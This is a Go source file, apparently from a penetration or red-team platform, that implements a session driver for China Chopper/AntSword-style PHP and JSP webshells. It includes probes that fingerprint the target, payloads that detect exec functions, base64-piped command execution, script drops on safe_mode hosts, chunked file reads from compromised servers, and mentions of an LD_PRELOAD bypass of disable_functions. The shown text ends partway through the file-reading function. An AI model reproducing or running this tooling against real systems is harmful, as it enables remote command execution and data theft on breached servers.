// http_shell.go 是 HTTP 一句话马会话驱动（菜刀/蚁剑式 POST 协议），P0 支持：
//
//   - PHP 一句话（eval 型）：POST 密码字段，值为 PHP 代码。命令执行函数按
//     exec→shell_exec→system→passthru 探测并记住可用者；safe_mode 目标改由
//     PHP 落脚本再 sh 执行。
//   - PHP 命令马（cmdshell，lang=phpcmd）：POST 密码字段，值直接是 shell 命令。
//   - JSP 一句话：POST 密码字段，值为 shell 命令（Runtime.exec("/bin/sh","-c",cmd)）。
//
// 所有执行回显用「每次请求随机生成的哨兵对」包裹：起始/结束 marker 都命中才取信
// 中间内容；缺失即视为失败（函数被禁/WAF 拦截/马失效），返回带语义的错误。
//
// 可选的加密传输（phpenc/jspenc）见 http_shell_enc.go：本文件的 payload 构造器
// 完全复用，HTTPShell.post 的 enc 分支把同一段 payload 改走密文通道。
package session

import (
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
	"sync"
	"time"
	"unicode/utf8"

	"golang.org/x/text/encoding/simplifiedchinese"
)

// ChunkSize 是文件读写的分块大小（64KB 原文，base64 后约 85KB）。
// 上限依据：Linux execve 单参数上限 MAX_ARG_STRLEN=128KB。
const ChunkSize = 64 * 1024

const (
	defaultHTTPTimeout = 15 * time.Second
	maxBodyRead        = 8 << 20 // 单次响应最大读取
)

// phpExecFuncs 是 PHP 命令执行函数的优先级顺序（探测与降级都按此）。
var phpExecFuncs = []string{"exec", "shell_exec", "system", "passthru"}

// ProbeInfo 是 register_session 探测返回的马型指纹。
type ProbeInfo struct {
	Kind        string   `json:"kind"`                // http_php / http_phpcmd / http_jsp / http_phpenc / http_jspenc
	Lang        string   `json:"lang"`                // php / phpcmd / jsp / phpenc / jspenc
	Variant     string   `json:"variant"`             // php: eval | assert; phpcmd: cmd
	Funcs       []string `json:"funcs"`               // php: 可用执行函数（按优先级序）
	Platform    string   `json:"platform"`            // linux | windows
	SafeMode    bool     `json:"safe_mode,omitempty"` // PHP safe_mode=1（exec 不能带 2>&1）
	ExecBlocked bool     `json:"exec_blocked,omitempty"`
	// disable_functions 绕过（移植自 ARTEX 0.4.8）：exec 系全禁 + mail()/putenv()
	// 可用时投递内嵌 .so 探活；Bypass="ld_preload" 表示构造器确实执行过。
	Mail       bool   `json:"mail,omitempty"`
	Putenv     bool   `json:"putenv,omitempty"`
	Bypass     string `json:"bypass,omitempty"`
	BypassLib  string `json:"bypass_lib,omitempty"`
	BypassNote string `json:"bypass_note,omitempty"`
}

// HTTPShell 是一句话马会话。零值不可用，经 Probe / NewHTTPShell 构造。
type HTTPShell struct {
	id       int64
	kind     string // http_php / http_phpcmd / http_jsp / http_phpenc / http_jspenc
	url      string
	password string // 连接密码 = POST 字段名
	lang     string // php / phpcmd / jsp
	variant  string // php: eval | assert; phpcmd: cmd
	platform string // linux | windows

	// 连接模型（人工登记的马不一定是菜刀式单字段）：
	//   method   : ""/POST（默认）| GET
	//   cmdParam : 空 = 菜刀式（字段名就是密码，值放载荷）；非空 = 传统双字段马
	//              （pass=<密码值>、<cmdParam>=<载荷>）
	//   encoding : auto（默认）| utf-8 | gbk | gb18030
	//   targetOS : "" | linux | windows
	method      string
	cmdParam    string
	encoding    string
	targetOS    string
	safeMode    bool
	execBlocked bool
	mailOK      bool
	putenvOK    bool
	bypass      string // 已确认可用的绕过：ld_preload
	bypassLib   string // 投递到目标侧的 .so 路径

	mu    sync.RWMutex
	funcs []string // php 可用执行函数（探测记忆）

	execMu sync.Mutex // per-session 执行串行锁（同会话并发执行输出串台）

	client *http.Client
	enc    *encTransport // 加密马（phpenc/jspenc）传输层；nil = 明文表单
}

// DirectHTTPClient 返回平台直连 HTTP 客户端：显式不走 HTTP_PROXY 等 env 代理。
// webshell 请求必须直连目标，避免进平台 MITM 代理形成回环。
func DirectHTTPClient(timeout time.Duration) *http.Client {
	if timeout <= 0 {
		timeout = defaultHTTPTimeout
	}
	return &http.Client{
		Timeout: timeout,
		Transport: &http.Transport{
			Proxy: nil, // 不用 http.ProxyFromEnvironment：目标请求必须直连
			// 已拿下的目标常见自签/IP 证书；会话通道的信任边界是凭据与出口，
			// 不是目标证书链。
			// 授权目标的 WebShell 常使用自签/IP 证书；会话信任边界是 vault 中的
			// 连接凭据，不是目标证书链。KAIYANG_SESSION_TLS_VERIFY=1 可强制校验。
			TLSClientConfig: &tls.Config{InsecureSkipVerify: sessionTLSInsecure()},
		},
	}
}

// NewHTTPShell 由已知参数构造会话（DB 恢复路径：马型已探测过，不重复探测）。
// lang: php / phpcmd / jsp。password 为空默认 "cmd"。
func NewHTTPShell(shellURL, password, lang string) (*HTTPShell, error) {
	s := &HTTPShell{
		url:      strings.TrimSpace(shellURL),
		password: password,
		lang:     strings.ToLower(strings.TrimSpace(lang)),
		client:   DirectHTTPClient(0),
	}
	if s.password == "" {
		s.password = "cmd"
	}
	switch s.lang {
	case "php":
		s.kind, s.platform = "http_php", "linux"
	case "phpcmd":
		s.kind, s.platform, s.variant = "http_phpcmd", "linux", "cmd"
	case "jsp":
		s.kind, s.platform = "http_jsp", "linux"
	default:
		return nil, opError("probe", "无法识别的 WebShell 语言: %q（支持 php/phpcmd/jsp）", lang)
	}
	if _, err := url.ParseRequestURI(s.url); err != nil {
		return nil, opError("probe", "非法 WebShell URL: %v", err)
	}
	return s, nil
}

// SetID 在落库后回填 sessions 表主键。
func (s *HTTPShell) SetID(id int64) { s.id = id }

// SetVariant 恢复已探测的 family（php: eval/assert）。
func (s *HTTPShell) SetVariant(v string) { s.variant = v }

// SetPlatform 恢复已探测的平台。
func (s *HTTPShell) SetPlatform(p string) {
	if p == "linux" || p == "windows" {
		s.platform = p
	}
}

// SetTransport 设置连接模型（人工登记的马需要；恢复路径由 Secret 回填）。
func (s *HTTPShell) SetTransport(method, cmdParam, encoding, targetOS string) {
	switch strings.ToUpper(strings.TrimSpace(method)) {
	case http.MethodGet:
		s.method = http.MethodGet
	default:
		s.method = http.MethodPost
	}
	s.cmdParam = strings.TrimSpace(cmdParam)
	switch strings.ToLower(strings.TrimSpace(encoding)) {
	case "utf-8", "utf8", "utf8mb4":
		s.encoding = "utf-8"
	case "gbk":
		s.encoding = "gbk"
	case "gb18030":
		s.encoding = "gb18030"
	default:
		s.encoding = "auto"
	}
	if p := strings.ToLower(strings.TrimSpace(targetOS)); p == "linux" || p == "windows" {
		s.targetOS = p
		s.platform = p
	}
}

func (s *HTTPShell) Method() string { return s.method }
func (s *HTTPShell) CmdParam() string {
	return s.cmdParam
}
func (s *HTTPShell) Encoding() string {
	if s.encoding == "" {
		return "auto"
	}
	return s.encoding
}
func (s *HTTPShell) TargetOS() string { return s.targetOS }

// SetFuncs 恢复已探测的 PHP 执行函数清单。
func (s *HTTPShell) SetFuncs(funcs []string) {
	s.mu.Lock()
	s.funcs = append([]string(nil), funcs...)
	s.mu.Unlock()
}

// Funcs 返回探测到的 PHP 执行函数（副本）。
func (s *HTTPShell) Funcs() []string {
	s.mu.RLock()
	defer s.mu.RUnlock()
	return append([]string(nil), s.funcs...)
}

func (s *HTTPShell) ID() int64    { return s.id }
func (s *HTTPShell) Kind() string { return s.kind }
func (s *HTTPShell) Lang() string { return s.lang }
func (s *HTTPShell) URL() string  { return s.url }

// isPHP 返回该会话是否走 PHP eval 代码执行通道。
func (s *HTTPShell) isPHP() bool                 { return s.lang == "php" }
func (s *HTTPShell) Close(context.Context) error { return nil } // HTTP 会话无资源

// Secret 是落库 secret JSON 的形态（连接参数，由 vault 加密存储）。
type Secret struct {
	URL      string   `json:"url"`
	Password string   `json:"password"`
	Lang     string   `json:"lang"`
	Variant  string   `json:"variant,omitempty"`
	Platform string   `json:"platform,omitempty"`
	Funcs    []string `json:"funcs,omitempty"`
	// 连接模型（人工登记的马需要；探测路径留空即默认值）
	Method      string `json:"method,omitempty"`
	CmdParam    string `json:"cmd_param,omitempty"`
	Encoding    string `json:"encoding,omitempty"`
	TargetOS    string `json:"target_os,omitempty"`
	SafeMode    bool   `json:"safe_mode,omitempty"`
	ExecBlocked bool   `json:"exec_blocked,omitempty"`
	// 加密马（phpenc/jspenc）专有：会话密钥（base64 32B）与锁存的加密模式。
	Key     string `json:"key,omitempty"`
	EncMode string `json:"enc_mode,omitempty"`
}

// Secret 导出当前连接参数（探测后的完整指纹）。
func (s *HTTPShell) Secret() Secret {
	sec := Secret{
		URL: s.url, Password: s.password, Lang: s.lang,
		Variant: s.variant, Platform: s.platform, Funcs: s.Funcs(),
		Method: s.method, CmdParam: s.cmdParam, Encoding: s.Encoding(), TargetOS: s.targetOS,
		SafeMode: s.safeMode, ExecBlocked: s.execBlocked,
	}
	if s.enc != nil {
		sec.Key = base64.StdEncoding.EncodeToString(s.enc.key)
		sec.EncMode = s.enc.Mode()
	}
	return sec
}

// RestoreHTTPShell 由 DB secret 重建会话（启动恢复，不重新探测）。
func RestoreHTTPShell(id int64, sec Secret) (*HTTPShell, error) {
	var s *HTTPShell
	var err error
	if sec.Key != "" {
		s, err = NewEncShell(sec.URL, sec.Lang, sec.Key)
	} else {
		s, err = NewHTTPShell(sec.URL, sec.Password, sec.Lang)
	}
	if err != nil {
		return nil, err
	}
	s.id = id
	s.SetTransport(sec.Method, sec.CmdParam, sec.Encoding, sec.TargetOS)
	s.SetVariant(sec.Variant)
	s.SetPlatform(sec.Platform)
	s.SetFuncs(sec.Funcs)
	s.safeMode = sec.SafeMode
	s.execBlocked = sec.ExecBlocked
	if s.enc != nil {
		s.enc.SetMode(sec.EncMode)
	}
	return s, nil
}

// ---------------- 传输 ----------------

// post 发一次表单 POST。网络层失败统一 *Error；响应体截断读取。
// 加密马（s.enc != nil）改走加密传输：同一 payload 经 op=exec 密文通道。
func (s *HTTPShell) post(ctx context.Context, fields url.Values, timeout time.Duration) (string, error) {
	body, _, err := s.postH(ctx, fields, timeout)
	return body, err
}

// postH 同 post，附带响应头（auto 判型用通用头信号区分 phpcmd/jsp）。
func (s *HTTPShell) postH(ctx context.Context, fields url.Values, timeout time.Duration) (string, http.Header, error) {
	payload := fields.Get(s.password)
	if s.enc != nil {
		body, err := s.enc.exec(ctx, payload, timeout)
		return body, nil, err
	}
	if timeout <= 0 {
		timeout = defaultHTTPTimeout
	}
	send := fields
	if s.cmdParam != "" {
		send = url.Values{}
		if s.password != "" {
			send.Set("pass", s.password)
		}
		send.Set(s.cmdParam, payload)
	}
	ctx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()
	var req *http.Request
	var err error
	if s.method == http.MethodGet {
		target := s.url
		if q := send.Encode(); q != "" {
			sep := "?"
			if strings.Contains(target, "?") {
				sep = "&"
			}
			target += sep + q
		}
		req, err = http.NewRequestWithContext(ctx, http.MethodGet, target, nil)
	} else {
		req, err = http.NewRequestWithContext(ctx, http.MethodPost, s.url,
			strings.NewReader(send.Encode()))
		if err == nil {
			req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		}
	}
	if err != nil {
		return "", nil, opError("http", "构造请求失败: %v", err)
	}
	req.Header.Set("User-Agent", "Mozilla/5.0 (KAIYANG)")
	resp, err := s.client.Do(req)
	if err != nil {
		return "", nil, opError("http", "HTTP 请求失败（马不可达：目标宕机/超时/连接重置）: %v", err)
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, maxBodyRead))
	if err != nil {
		return "", nil, opError("http", "读取响应失败: %v", err)
	}
	if resp.StatusCode >= 400 {
		return decodeShellOutput(body, s.encoding), resp.Header, opError("http", "疑似被拦/马被删除：目标返回 HTTP %d: %s",
			resp.StatusCode, excerpt(decodeShellOutput(body, s.encoding), 200))
	}
	return decodeShellOutput(body, s.encoding), resp.Header, nil
}

// decodeShellOutput 按连接配置解码响应体：
//
//	auto（默认）：合法 UTF-8 原样返回；否则按 GB18030 兜底（GBK 超集）。
func decodeShellOutput(raw []byte, encoding string) string {
	switch strings.ToLower(strings.TrimSpace(encoding)) {
	case "utf-8", "utf8", "utf8mb4":
		return string(raw)
	case "gbk":
		if dec, err := simplifiedchinese.GBK.NewDecoder().Bytes(raw); err == nil {
			return string(dec)
		}
	case "gb18030":
		if dec, err := simplifiedchinese.GB18030.NewDecoder().Bytes(raw); err == nil {
			return string(dec)
		}
	}
	if utf8.Valid(raw) {
		return string(raw)
	}
	if dec, err := simplifiedchinese.GB18030.NewDecoder().Bytes(raw); err == nil {
		return string(dec)
	}
	return string(raw)
}

// ---------------- 哨兵 ----------------

// sentinel 是一次请求一对的随机哨兵。随机化防回显污染/粘连/误命中。
type sentinel struct{ start, end string }

func newSentinel() sentinel {
	var b [8]byte
	_, _ = rand.Read(b[:])
	h := hex.EncodeToString(b[:])
	return sentinel{start: h[:8], end: h[8:] + h[:4]}
}

// extract 取出哨兵包裹的内容。start 取首次出现、end 取 start 之后的首次出现。
func (m sentinel) extract(body string) (string, bool) {
	i := strings.Index(body, m.start)
	if i < 0 {
		return "", false
	}
	rest := body[i+len(m.start):]
	j := strings.Index(rest, m.end)
	if j < 0 {
		return "", false
	}
	return rest[:j], true
}

// excerpt 截断回显摘要（报错用，防巨型 body 灌进上下文）。
func excerpt(s string, n int) string {
	s = strings.TrimSpace(s)
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}

func b64e(data []byte) string { return base64.StdEncoding.EncodeToString(data) }

// ---------------- 探测 ----------------

// Probe 探测 url 上的一句话马：发无害探针（echo 哨兵），按回显判定马型与可用
// 执行函数。lang 为 "auto" 时按「eval 探针与 cmd 探针分开打」的顺序判型。
func Probe(ctx context.Context, shellURL, password, lang string) (*HTTPShell, ProbeInfo, error) {
	return ProbeWithOptions(ctx, shellURL, password, lang, ProbeOptions{})
}

// ProbeOptions 是人工登记时的连接模型；零值即历史默认（菜刀式单字段 + POST + auto 编码）。
type ProbeOptions struct{ Method, CmdParam, Encoding, TargetOS string }

func (o ProbeOptions) apply(s *HTTPShell) *HTTPShell {
	if s == nil {
		return s
	}
	s.SetTransport(o.Method, o.CmdParam, o.Encoding, o.TargetOS)
	return s
}

// ProbeWithOptions 与 Probe 相同，但先按连接模型装好传输再探测。
func ProbeWithOptions(ctx context.Context, shellURL, password, lang string, opts ProbeOptions) (*HTTPShell, ProbeInfo, error) {
	lang = strings.ToLower(strings.TrimSpace(lang))
	if lang == "" || lang == "auto" {
		return probeAutoWith(ctx, shellURL, password, opts)
	}
	s, err := NewHTTPShell(shellURL, password, lang)
	if err != nil {
		return nil, ProbeInfo{}, err
	}
	opts.apply(s)
	info, err := s.probe(ctx)
	if err != nil {
		return nil, ProbeInfo{}, err
	}
	return s, info, nil
}

// probeAutoWith 自动判型：
//
//	① PHP eval 探针——PHP 专属语法（字符串拼接+算术求值），sh 命令马吃不下；
//	② sh 命令探针（一次）——命中即命令马，再按通用响应头信号区分 phpcmd/jsp。
func probeAutoWith(ctx context.Context, shellURL, password string, opts ProbeOptions) (*HTTPShell, ProbeInfo, error) {
	var errs []string
	if s, err := NewHTTPShell(shellURL, password, "php"); err == nil {
		opts.apply(s)
		if info, perr := s.probe(ctx); perr == nil {
			return s, info, nil
		} else {
			errs = append(errs, fmt.Sprintf("[php-eval] %v", perr))
		}
	}
	hdr, err := probeCmdEcho(ctx, shellURL, password, "linux", opts)
	if err == nil {
		lang := "phpcmd"
		if !phpServerHint(hdr) && javaContainerHint(hdr) {
			lang = "jsp"
		}
		s, cerr := NewHTTPShell(shellURL, password, lang)
		if cerr != nil {
			return nil, ProbeInfo{}, cerr
		}
		opts.apply(s)
		return s, ProbeInfo{Kind: s.kind, Lang: lang, Variant: s.variant, Platform: "linux"}, nil
	}
	errs = append(errs, fmt.Sprintf("[sh-cmd] %v", err))
	return nil, ProbeInfo{}, opError("probe", "马型探测失败：%s", strings.Join(errs, "; "))
}

// probeCmdEcho 发一次 sh 命令回显探针，命中返回响应头（供 phpcmd/jsp 判型）。
func probeCmdEcho(ctx context.Context, shellURL, password, platform string, opts ProbeOptions) (http.Header, error) {
	s, err := NewHTTPShell(shellURL, password, "phpcmd")
	if err != nil {
		return nil, err
	}
	opts.apply(s)
	m := newSentinel()
	cmd, want := echoProbeCommand(m, platform)
	body, hdr, err := s.postH(ctx, url.Values{s.password: {cmd}}, 0)
	if err != nil {
		return nil, err
	}
	if !strings.Contains(body, want) {
		return nil, opError("probe", "命令探针哨兵未回显：不是命令执行型马（POST 字段不是 shell 命令），或响应被 WAF 改写。回显摘要: %q",
			excerpt(body, 200))
	}
	return hdr, nil
}

// phpServerHint 按通用响应头识别 PHP 服务端（X-Powered-By）。
func phpServerHint(h http.Header) bool {
	if h == nil {
		return false
	}
	return strings.Contains(strings.ToLower(h.Get("X-Powered-By")), "php")
}

// javaContainerHint 按通用响应头信号识别 Java 容器。
func javaContainerHint(h http.Header) bool {
	if h == nil {
		return false
	}
	for _, c := range h.Values("Set-Cookie") {
		if strings.Contains(strings.ToUpper(c), "JSESSIONID") {
			return true
		}
	}
	server := strings.ToLower(h.Get("Server"))
	for _, sig := range []string{"coyote", "tomcat", "jetty", "glassfish", "jboss", "wildfly", "weblogic", "websphere", "resin", "servlet"} {
		if strings.Contains(server, sig) {
			return true
		}
	}
	powered := strings.ToLower(h.Get("X-Powered-By"))
	return strings.Contains(powered, "servlet") || strings.Contains(powered, "jsp")
}

// probe 按已选语言探测并填充 variant/funcs/platform。
func (s *HTTPShell) probe(ctx context.Context) (ProbeInfo, error) {
	info := ProbeInfo{Kind: s.kind, Lang: s.lang, Platform: s.platform}
	switch s.lang {
	case "php":
		// 1) 存活探针：PHP 专属语法（字符串拼接 + 算术求值）。命令马把它当 shell
		// 命令执行时 `(20+22)` 是语法错误，绝不可能回出 S42E。
		m := newSentinel()
		body, err := s.post(ctx, url.Values{s.password: {`echo "` + m.start + `".(20+22)."` + m.end + `";`}}, 0)
		if err != nil {
			return info, err
		}
		if !strings.Contains(body, m.start+"42"+m.end) {
			return info, opError("probe", "eval 探针哨兵未回显：不是 PHP 代码执行型一句话（探针协议不匹配），或响应被 WAF 改写。回显摘要: %q", excerpt(body, 200))
		}
		// 2) family 分辨：debug_backtrace 首帧函数名 eval / assert。
		fm := newSentinel()
		famPayload := `echo "` + fm.start + `";` +
			`$bt=@debug_backtrace(DEBUG_BACKTRACE_IGNORE_ARGS,1);` +
			`echo (($bt[0]['function']??'')==='assert'?'assert':'eval');` +
			`echo "` + fm.end + `";`
		fbody, err := s.post(ctx, url.Values{s.password: {famPayload}}, 0)
		if err == nil {
			if out, ok := fm.extract(fbody); ok {
				info.Variant = strings.TrimSpace(out)
			}
		}
		if info.Variant != "assert" {
			info.Variant = "eval"
		}
		s.variant = info.Variant
		// 3) 能力指纹：exec 系函数 + safe_mode（无害 function_exists 探针）。
		caps, err := s.probePHPCaps(ctx)
		if err != nil {
			return info, err
		}
		info.Funcs = caps.funcs
		info.SafeMode = caps.safeMode
		s.safeMode = caps.safeMode
		info.ExecBlocked = !caps.execRan
		s.execBlocked = !caps.execRan
		s.SetFuncs(caps.funcs)
		info.Mail, info.Putenv = caps.mail, caps.putenv
		s.mailOK, s.putenvOK = caps.mail, caps.putenv
		// exec 系全禁时，唯一还能跑命令的路是内建 LD_PRELOAD 绕过。
		// 前提（mail()+putenv()）不满足就如实写进 BypassNote，不伪造可用。
		if len(caps.funcs) == 0 {
			if caps.mail && caps.putenv {
				s.probeBypass(ctx, &info)
			} else {
				info.BypassNote = "mail()/putenv() 不全可用，LD_PRELOAD 绕过前提不满足"
			}
		}
		return info, nil
	case "phpcmd":
		if err := s.probeEcho(ctx, "linux"); err != nil {
			return info, err
		}
		s.platform = "linux"
		info.Platform = "linux"
		info.Variant = "cmd"
		return info, nil
	case "jsp":
		if err := s.probeEcho(ctx, "linux"); err != nil {
			return info, err
		}
		s.platform = "linux"
		info.Platform = "linux"
		return info, nil
	}
	return info, opError("probe", "未支持的语言 %q", s.lang)
}

// echoProbeCommand 构造命令回显探针：linux 用 POSIX 算术展开 $((40+2))。
func echoProbeCommand(m sentinel, platform string) (cmd, want string) {
	if platform == "windows" {
		return "echo " + m.start + "%KAIYANG_PROBE_UNSET%" + m.end, m.start + m.end
	}
	return "echo " + m.start + "$((40+2))" + m.end + " 2>&1", m.start + "42" + m.end
}

// probeEcho 探测命令回显型马（phpcmd/JSP）。
func (s *HTTPShell) probeEcho(ctx context.Context, platform string) error {
	m := newSentinel()
	cmd, want := echoProbeCommand(m, platform)
	body, err := s.post(ctx, url.Values{s.password: {cmd}}, 0)
	if err != nil {
		return err
	}
	if !strings.Contains(body, want) {
		return opError("probe", "哨兵未回显：不是 %s 命令回显型一句话（探针协议不匹配），或响应被 WAF 改写。回显摘要: %q",
			strings.ToUpper(s.lang), excerpt(body, 200))
	}
	return nil
}

// phpCaps 是 PHP eval 马的能力指纹：可用执行函数 + safe_mode。
type phpCaps struct {
	funcs    []string
	mail     bool
	putenv   bool
	safeMode bool
	execRan  bool // @exec("whoami") 是否真的拿得到 stdout
}

// probePHPCaps 枚举目标 PHP 可用的命令执行函数（无害 function_exists 探针）。
func (s *HTTPShell) probePHPCaps(ctx context.Context) (phpCaps, error) {
	var caps phpCaps
	m := newSentinel()
	payload := `echo "` + m.start + `";` +
		`foreach(array("exec","shell_exec","system","passthru") as $f){if(function_exists($f)){echo $f.",";}}` +
		`if(function_exists("ini_get")&&@ini_get("safe_mode")){echo "SAFEMODE,";}` +
		`if(function_exists("mail")){echo "MAILOK,";}` +
		`if(function_exists("putenv")){echo "PUTENVOK,";}` +
		`@exec("whoami",$e);if(implode("",$e)!==""){echo "EXECRUN,";}` +
		`echo "` + m.end + `";`
	body, err := s.post(ctx, url.Values{s.password: {payload}}, 0)
	if err != nil {
		return caps, err
	}
	out, ok := m.extract(body)
	if !ok {
		return caps, opError("probe", "函数枚举哨兵缺失（疑似被 WAF 拦截/改写）。回显摘要: %q", excerpt(body, 200))
	}
	have := map[string]bool{}
	for _, f := range strings.Split(out, ",") {
		have[strings.TrimSpace(f)] = true
	}
	for _, f := range phpExecFuncs {
		if have[f] {
			caps.funcs = append(caps.funcs, f)
		}
	}
	caps.safeMode = have["SAFEMODE"]
	caps.mail = have["MAILOK"]
	caps.putenv = have["PUTENVOK"]
	caps.execRan = have["EXECRUN"]
	return caps, nil
}

// Test 是接口要求的连通性检查：重发存活探针。加密马走 op=probe 加密探针。
func (s *HTTPShell) Test(ctx context.Context) error {
	if s.enc != nil {
		return s.enc.probe(ctx, 0)
	}
	switch s.lang {
	case "php":
		m := newSentinel()
		body, err := s.post(ctx, url.Values{s.password: {`echo "` + m.start + `".(20+22)."` + m.end + `";`}}, 0)
		if err != nil {
			return err
		}
		if !strings.Contains(body, m.start+"42"+m.end) {
			return opError("test", "哨兵未回显：马已失效或响应被拦截/改写。回显摘要: %q", excerpt(body, 200))
		}
		return nil
	default:
		return s.probeEcho(ctx, s.platform)
	}
}

// ---------------- 命令执行 ----------------

// needsScriptDrop 判定命令是否走「引号规避落盘」：含单引号/双引号/换行/反斜杠的
// 复杂命令，内联进哨兵包装层会被多层 shell 撕碎。
func needsScriptDrop(cmd string) bool {
	return strings.ContainsAny(cmd, "'\"\n\\")
}

// scriptDrop 把命令 base64 后直接管道给 sh 执行：包装层只见
// `echo <b64> | base64 -d | sh`（无引号风险），命令本体不再被任何一层 shell 重新解析。
func scriptDrop(cmd string) string {
	return "echo " + b64e([]byte(cmd)) + " | base64 -d | sh"
}

// Exec 执行一条 shell 命令。stderr 合并进 stdout（webshell 无法分离）。
func (s *HTTPShell) Exec(ctx context.Context, cmd string, timeout time.Duration) (string, string, error) {
	cmd = strings.TrimSpace(cmd)
	if cmd == "" {
		return "", "", opError("exec", "空命令")
	}
	s.execMu.Lock()
	defer s.execMu.Unlock()
	// PHP safe_mode：escapeshellcmd 会把 | & ; < > 引号等全部转义，内联包装层
	// 根本到不了 shell；改由 PHP 侧 file_put_contents 落脚本再 `sh <文件>`。
	if needsScriptDrop(cmd) && !(s.isPHP() && s.safeMode) {
		cmd = scriptDrop(cmd)
	}
	if s.isPHP() {
		return s.execPHP(ctx, cmd, timeout, true)
	}
	return s.execSh(ctx, cmd, timeout)
}

// execSh 是 JSP(linux sh) 路径：命令嵌进哨兵包装，一次 shell 解析。
func (s *HTTPShell) execSh(ctx context.Context, cmd string, timeout time.Duration) (string, string, error) {
	m := newSentinel()
	wrapped := "echo " + m.start + "; " + cmd + " 2>&1; echo " + m.end
	body, err := s.post(ctx, url.Values{s.password: {wrapped}}, timeout)
	if err != nil {
		return "", "", err
	}
	out, ok := m.extract(body)
	if !ok {
		return "", "", opError("exec", "回显缺失哨兵：命令可能被 WAF 拦截或马已失效。回显摘要: %q", excerpt(body, 400))
	}
	return strings.Trim(out, "\r\n"), "", nil
}

// phpExecPayload 生成指定函数的执行 payload（function_exists 守护）。
func phpExecPayload(cmd, fn string, m sentinel, mergeStderr bool) string {
	c := `$c=base64_decode("` + b64e([]byte(cmd)) + `");`
	cmdExpr := `$c`
	if mergeStderr {
		cmdExpr = `$c." 2>&1"`
	}
	body := `echo "NOFUNC";`
	switch fn {
	case "exec":
		body = `@exec(` + cmdExpr + `,$o);echo implode("\n",$o);`
	case "shell_exec":
		body = `echo @shell_exec(` + cmdExpr + `);`
	case "system":
		body = `@system(` + cmdExpr + `);`
	case "passthru":
		body = `@passthru(` + cmdExpr + `);`
	}
	return `echo "` + m.start + `";` + c +
		`if(function_exists("` + fn + `")){` + body + `}else{echo "NOFUNC";}` +
		`echo "\n` + m.end + `";`
}

// phpSafeModePayload 是 safe_mode 目标上的执行 payload：PHP 落 .sh 再 `sh <文件>`。
func phpSafeModePayload(cmd, fn string, m sentinel) string {
	var b [6]byte
	_, _ = rand.Read(b[:])
	name := ".kaiyang_" + hex.EncodeToString(b[:]) + ".sh"
	script := "exec 2>&1\n" + cmd
	b64 := b64e([]byte(script))

	body := `echo "NOFUNC";`
	switch fn {
	case "exec":
		body = `@exec("sh ".$p,$o);echo implode("\n",$o);`
	case "shell_exec":
		body = `echo @shell_exec("sh ".$p);`
	case "system":
		body = `@system("sh ".$p);`
	case "passthru":
		body = `@passthru("sh ".$p);`
	}
	return `echo "` + m.start + `";` +
		`$dirs=array(@dirname(__FILE__),@getcwd(),(function_exists("sys_get_temp_dir")?@sys_get_temp_dir():""));` +
		`$p="";foreach($dirs as $d){if($p===""&&$d&&@is_dir($d)&&@is_writable($d)){$p=$d."/` + name + `";}}` +
		`if($p!==""&&@file_put_contents($p,base64_decode("` + b64 + `"))!==false){` + body + `@unlink($p);}else{echo "NOWRITE";}` +
		`echo "\n` + m.end + `";`
}

// execPHP 按记忆的可用函数执行；首选函数失败时按优先级降级重试。
func (s *HTTPShell) execPHP(ctx context.Context, cmd string, timeout time.Duration, allowReprobe bool) (string, string, error) {
	if s.execBlocked {
		return "", "", opError("exec", "目标禁止 shell 命令执行（safe_mode_exec_dir / disable_functions）：session_exec 不可用。"+
			"请改用 session_read/session_write 读写文件")
	}
	funcs := s.Funcs()
	if len(funcs) == 0 {
		return "", "", opError("exec", "目标 PHP 禁用了 exec/shell_exec/system/passthru（disable_functions），session_exec 直执行不可用；文件读写仍可用")
	}
	var lastErr error
	for _, fn := range funcs {
		m := newSentinel()
		payload := ""
		if s.safeMode {
			payload = phpSafeModePayload(cmd, fn, m)
		} else {
			payload = phpExecPayload(cmd, fn, m, true)
		}
		body, err := s.post(ctx, url.Values{s.password: {payload}}, timeout)
		if err != nil {
			return "", "", err // 传输层失败不重试（马大概率已死）
		}
		out, ok := m.extract(body)
		if !ok {
			lastErr = opError("exec", "函数 %s 回显缺失哨兵（可能被禁/疑似被 WAF 拦截）。回显摘要: %q", fn, excerpt(body, 400))
			continue
		}
		if strings.Contains(out, "NOFUNC") {
			lastErr = opError("exec", "function_exists(%s) 为假：该函数已被 disable_functions 禁用", fn)
			continue
		}
		return strings.Trim(out, "\r\n"), "", nil
	}
	if allowReprobe {
		if caps, err := s.probePHPCaps(ctx); err == nil {
			s.SetFuncs(caps.funcs)
			if len(caps.funcs) > 0 && !sameStrings(caps.funcs, funcs) {
				return s.execPHP(ctx, cmd, timeout, false)
			}
		}
	}
	if lastErr != nil {
		return "", "", lastErr
	}
	return "", "", opError("exec", "目标 PHP 禁用了全部命令执行函数（disable_functions）")
}

func sameStrings(a, b []string) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}

// ---------------- 文件操作 ----------------

// phpFileOp 发一个 PHP 文件操作 payload 并取哨兵内容。
func (s *HTTPShell) phpFileOp(ctx context.Context, payload string, m sentinel, timeout time.Duration) (string, error) {
	body, err := s.post(ctx, url.Values{s.password: {payload}}, timeout)
	if err != nil {
		return "", err
	}
	out, ok := m.extract(body)
	if !ok {
		return "", opError("file", "文件操作回显缺失哨兵（可能被 WAF 拦截）。回显摘要: %q", excerpt(body, 300))
	}
	return out, nil
}

// ReadFile 读目标侧文件，按 ChunkSize 分块（base64 回传）。
func (s *HTTPShell) ReadFile(ctx context.Context, path string) ([]byte, error) {
	if strings.TrimSpace(path) == "" {
		return nil, opError("read", "path 为空")
	}
	if !s.isPHP() {
		return s.readFileShell(ctx, path)
	}
	var out []byte
	for offset := 0; ; offset += ChunkSize {
		m := newSentinel()
		payload := `echo "` + m.start + `";` +
			`$f=base64_decode("` + b64e([]byte(path)) + `");` +
			`$h=@fopen($f,"rb");if(!$h){echo "READFAIL";}` +
			`else{@fseek($h,` + fmt.Sprint(offset) + `);echo base64_encode(@fread($h,` + fmt.Sprint(ChunkSize) + `));@fclose($h);}` +
			`echo "\n` + m.end + `";`
		raw, err := s.phpFileOp(ctx, payload, m, 30*time.Second)
		if err != nil {
			return nil, err
		}
		if strings.Contains(raw, "READFAIL") {
